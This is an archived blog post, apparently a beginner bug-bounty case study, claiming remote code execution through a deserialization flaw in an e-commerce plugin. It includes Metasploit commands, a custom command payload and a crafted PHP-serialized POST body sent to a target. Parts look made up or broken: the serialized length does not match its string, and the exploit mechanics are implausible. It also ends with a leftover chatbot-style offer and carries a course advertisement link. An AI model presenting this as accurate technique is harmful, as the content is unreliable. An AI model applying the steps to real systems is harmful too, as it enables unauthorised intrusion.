# ️ How I Earned a $600 Bug Bounty with Metasploit (Beginner-Friendly Case Study)

- **Source URL:** https://medium.com/@carylrobert16/%EF%B8%8F-how-i-earned-a-600-bug-bounty-with-metasploit-beginner-friendly-case-study-04348d022941?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250826165508/https://medium.com/@carylrobert16/%EF%B8%8F-how-i-earned-a-600-bug-bounty-with-metasploit-beginner-friendly-case-study-04348d022941
- **Fetched:** 2026-12-13
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/10736 (id 10736)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# 🛍️🔒 How I Earned a $600 Bug Bounty with Metasploit (Beginner-Friendly Case Study)

# 🧭 1. Recon Example

I first checked the ecommerce site’s response headers and version info.

`curl -I https://store.example.com`
Output (simplified):

```
Server: Apache/2.4.29
X-Powered-By: PHP/7.2
Set-Cookie: PHPSESSID=abcd1234
Plugin-Version: MediaLib 2.0.1
```
👉 That `MediaLib 2.0.1` plugin was **outdated** and had a known CVE for unsafe deserialization.

# 🧪 2. Lab Validation Example

Before touching the real target, I spun up **Metasploitable** + the vulnerable plugin locally.

Inside Metasploit:

```
msfconsole
use exploit/multi/http/medialib_deserialization
set RHOSTS 192.168.1.105
set RPORT 80
check
```
Output:

`[*] The target appears vulnerable.`
👉 This told me the plugin version in my **lab** was exploitable.

# 🛠️ 3. Harmless Proof-of-Concept Payload

Instead of a reverse shell, I set a **benign payload** that only printed a safe string.

```
set PAYLOAD cmd/unix/custom
set CMD "echo SAFE_PROOF_123"
run
```
Lab Output:

```
[*] Exploit completed
SAFE_PROOF_123
```
👉 That’s the exact marker I wanted. Safe, non-destructive.

**LEARN PENETRATION TESTING AND ETHICAL HACKING FROM SCRATCH CLICK HERE TO ENROLL :** [https://cybervolt.cfd/courses/penetration-testing-with-kali-linux-video-course/](https://cybervolt.cfd/courses/penetration-testing-with-kali-linux-video-course/)

# 🔍 4. Minimal Test on Target

On the real ecommerce target, I **sent just one request**:

Example Request (simplified):

```
POST /medialib/upload HTTP/1.1
Host: store.example.com
Content-Type: application/x-www-form-urlencoded
```
`payload=O:8:"ExploitMe":1:{s:4:"data";s:13:"echo SAFE_PROOF_123";}`
Response:

`SAFE_PROOF_123`
👉 Proof the plugin executed input (bad news for them, good for security awareness).

# 📑 5. Report Snippet Example

Here’s part of what I submitted:

**Title:** Remote Code Execution via MediaLib Plugin (v2.0.1)

**Impact:** Allows attackers to execute arbitrary commands on the server.

**Steps to Reproduce:**

1. Send crafted request to `/medialib/upload`.
2. Observe execution of arbitrary command (`echo SAFE_PROOF_123`).
**Evidence:**
Screenshot of response with`SAFE_PROOF_123`.
**Recommendation:** Update to MediaLib 2.2.4 or newer (patched), and enforce strict input validation.

# 🎉 6. Outcome

- Triager confirmed RCE risk.
- Dev team patched plugin.
- I received **$600 bounty**.

✅ **Beginner Takeaway:**

Even without “hacking deep,” a **carefully crafted harmless payload** plus a **clear report** can land real rewards. Always test in labs first, then do **minimal impact checks** on real systems.

Would you like me to make this into a **full bug bounty report template** (with placeholders for target, PoC, impact, and remediation) that you can reuse in your own submissions?
